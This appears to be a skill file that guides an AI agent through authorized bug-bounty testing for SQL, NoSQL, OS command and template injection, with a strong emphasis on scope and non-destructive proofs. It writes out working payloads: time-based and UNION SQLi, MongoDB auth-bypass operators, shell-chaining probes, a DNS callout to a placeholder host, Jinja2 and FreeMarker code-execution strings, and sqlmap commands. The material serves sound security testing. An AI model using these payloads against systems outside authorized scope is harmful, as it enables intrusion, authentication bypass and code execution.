---
name: bounty-injection
description: Bug-bounty injection: SQL/NoSQL/command/template injection — detection, confirmation, sqlmap against in-scope targets, and safe PoCs that prove the bug without dumping real data or running destructive commands.
---

# Bug-Bounty Injection

**When to use:** You suspect a server-side injection — SQL, NoSQL, OS command, or template (SSTI) — on an in-scope bounty asset and need to detect it, confirm it, and prove impact with a minimal, non-destructive PoC.

**Scope & authorization:** In-scope assets only. Injection PoCs must prove the flaw **without harm**: no dumping real user PII, no `DROP`/`DELETE`/`UPDATE`/`INSERT` against production data, no destructive or resource-exhausting OS commands, no data exfiltration beyond a tiny harmless proof (a version string, `1`, your own row). Prefer read-only, boolean, or time-based confirmation. Tune `sqlmap` to be safe (low risk, no dump of real data). Reach the target only through Breacher's scope-checked tubes / SOCKS proxy / intercepting web proxy.

Cross-reference **ctf-web** (methodology, LFI/SSRF/deserialization) and **bounty-xss** (client-side).

---

## 1. Methodology checklist

1. **Enumerate every input.** URL params, POST bodies (form & JSON), headers, cookies, path segments, file uploads, search/filter/sort params, `ORDER BY`-style fields. Each is a candidate; note the data type expected.
2. **Detect** per class with safe probes (section 3) — error-based, boolean-differential, and time-based tells.
3. **Confirm** the injection is real and determine the type/engine (which DB, which template engine, shell vs direct exec).
4. **Scope the impact** with the *least* intrusive confirmation that proves it — e.g. return the DB version, a boolean oracle, a controlled time delay, or `whoami`-equivalent. Do not escalate to dumping tables of real data.
5. **Capture a minimal PoC** (one request, safe payload). Report comes later (Stage 21).

Always use the **intercepting web proxy**: capture a real request, save it, and replay/mutate a single parameter at a time. Save requests to files for `sqlmap -r`.

---

## 2. Tools to reach for

```bash
# Automated discovery/verification across hosts (then verify by hand)
nuclei -u https://TARGET -tags sqli,injection,ssti,rce

# sqlmap from a URL
sqlmap -u 'https://TARGET/item?id=1' --batch --level 2 --risk 1

# sqlmap from a saved proxy request (preserves auth cookies, JSON, headers)
sqlmap -r request.txt --batch --level 2 --risk 1

# fuzz a parameter with injection markers and watch response size/time
ffuf -u "https://TARGET/item?id=FUZZ" -w sqli-and-sleep-payloads.txt -mc all
```

`sqlmap` safe defaults for bounty: keep `--level`/`--risk` low to start (risk 2–3 can issue heavier/stacked queries), use `--technique=BEUT` as needed, and **stop at proof** — `--banner`/`--current-user`/`--current-db`/`--is-dba` demonstrate the flaw. Avoid `--dump`/`--dump-all` on production (that's real user data); if you must show a row, `--dump -T <table> --where "id=<your-own-test-id>" --start 1 --stop 1`. Never use `--os-shell`/`--os-pwn`/`--sql-shell` for stacked writes on a live target unless the program explicitly allows it. Use `--flush-session` when re-testing; `--proxy` to route through the SOCKS/intercepting proxy if needed.

---

## 3. Detection & confirmation by class

### SQL injection
**Error-based tell:** append `'` then `''` — a 500/SQL error on one but not the other suggests injection.
**Boolean oracle** (works even without visible errors):
```
id=1 AND 1=1     -> normal page
id=1 AND 1=2     -> different/empty page   (differential = injectable)
```
String context: `id=1' AND '1'='1` vs `id=1' AND '1'='2`.
**Time-based** (blind, no visible diff) — minimal, safe delay:
```
MySQL:      1 AND SLEEP(5)            1' AND SLEEP(5)-- -
Postgres:   1; SELECT pg_sleep(5)--   (prefer non-stacked: 1 AND 1=(SELECT 1 FROM pg_sleep(5)))
MSSQL:      1; WAITFOR DELAY '0:0:5'--
Oracle:     1 AND 1=(SELECT 1 FROM dual WHERE DBMS_LOCK.SLEEP(5) IS NULL)
```
Confirm it's the injection (not jitter) by toggling the delay 0↔5↔10 and seeing response time track it.
**UNION** (column count via `ORDER BY N` or `UNION SELECT NULL,NULL,...`): a benign proof is to surface the **version** string only:
```
-1 UNION SELECT NULL, @@version, NULL-- -        # MySQL/MSSQL
-1 UNION SELECT NULL, version(), NULL-- -         # Postgres
```
Then hand off to `sqlmap -r request.txt --batch --banner --current-user` to confirm cleanly. **Proof = version/current-user, not customer data.**

### NoSQL injection (MongoDB et al.)
**Auth bypass / operator injection** — in JSON bodies:
```json
{"user":"admin","pass":{"$ne":null}}
{"user":{"$gt":""},"pass":{"$gt":""}}
{"user":"admin","pass":{"$regex":"^a"}}     // boolean oracle, char by char
```
In query strings (param-array syntax):
```
user[$ne]=&pass[$ne]=
user=admin&pass[$regex]=.*
```
**Time-based (blind):** `{"$where":"sleep(5000)"}` where `$where`/JS eval is reachable. Confirm by toggling the delay. **JS injection** in `$where`: `'; return true; var x='` style — probe carefully, don't run heavy loops.
Proof: demonstrate the auth bypass into **your own** test account, or a boolean/time oracle — don't enumerate other users.

### OS command injection
Parameters feeding shell commands (ping/host/convert/export/filename/backup features). **Detection — separators & chaining:**
```
; id        | id        || id        & id        && id
`id`        $(id)       %0a id                     # newline
```
URL-encode as needed (`%3B`=`;`, `%7C`=`|`, `%26`=`&`). **Blind confirmation** without any destructive command:
```
; sleep 5          | sleep 5          $(sleep 5)         `sleep 5`     # Unix time-based
& ping -n 5 127.0.0.1 &                                                 # Windows delay
; nslookup <rand>.YOURHOST ;                                            # OOB DNS callout
```
Toggle the sleep duration to confirm. The only "proof" commands you run are **read-only and harmless** — `id`, `whoami`, `hostname`, `uname -a`, `sleep`, or a DNS/HTTP callout to a host you control. **Never** run `rm`, `curl|sh`, fork bombs, write files, modify data, or pull sensitive files. For a report, `id`/`whoami` output (showing the executing user) is sufficient impact.

### Template injection (SSTI)
Probe with `{{7*7}}` / `${7*7}` / `#{7*7}` / `<%= 7*7 %>` and a breaker polyglot `${{<%[%'"}}%\`:
- `49` from `{{7*7}}` → Jinja2/Twig/Nunjucks family.
- `49` from `${7*7}` → FreeMarker/Velocity/Spring EL.
- `49` from `#{7*7}` → Ruby/Thymeleaf-ish; `<%= 7*7 %>` → ERB/EJS.

Identify the engine before escalating. For a **safe PoC**, prefer a pure-computation proof (`{{7*7}}`→`49`, or `{{7*'7'}}`→`7777777` which distinguishes Jinja2 from Twig) rather than immediately running RCE. If you must prove RCE on an authorized target, run only a harmless read-only command:
```
Jinja2:    {{ cycler.__init__.__globals__.os.popen('id').read() }}
FreeMarker:${"freemarker.template.utility.Execute"?new()("id")}
ERB:       <%= `id` %>
```
Stop at `id`/`whoami`. No destructive actions, no reading sensitive files beyond what minimally proves code execution.

---

## 4. Confirming impact & minimal non-destructive PoC

**The proof hierarchy (prefer the lowest that convinces a triager):**
1. **Deterministic oracle** — boolean differential (`AND 1=1` vs `1=2`) or controlled **time delay** that tracks the value you set (5s vs 10s). Strongest safe signal for blind cases.
2. **Harmless readout** — DB version/current-user (SQLi), executing OS user via `id`/`whoami` (command inj), arithmetic evaluation `49`/`7777777` (SSTI), auth bypass into **your own** account (NoSQLi).
3. **OOB callout** — DNS/HTTP ping to a collaborator host you control (for fully blind/firewalled cases). Send only a random nonce, never target data.

**Minimal PoC rules:**
- One request, one parameter, one payload — reproducible from a saved proxy request. Give the exact request (method, URL, body, which header/param), the payload, and the observed differential (error / response diff / timing / returned version).
- **Do not** `--dump` real tables, exfiltrate PII, run stacked writes, or execute anything destructive. If you ran `sqlmap`, show the safe flags you used (`--banner`, `--current-user`, `--is-dba`) and their output — not a data dump.
- If you need to show one row to prove reach, use **your own** test record (`WHERE id=<your test id>`), not another user's.
- Record enough that a triager can re-verify safely in their own session.

Keep the footprint tiny and reversible. Evidence capture and the full write-up are a later stage (Stage 21) — here, cleanly and safely establish that the injection is real.
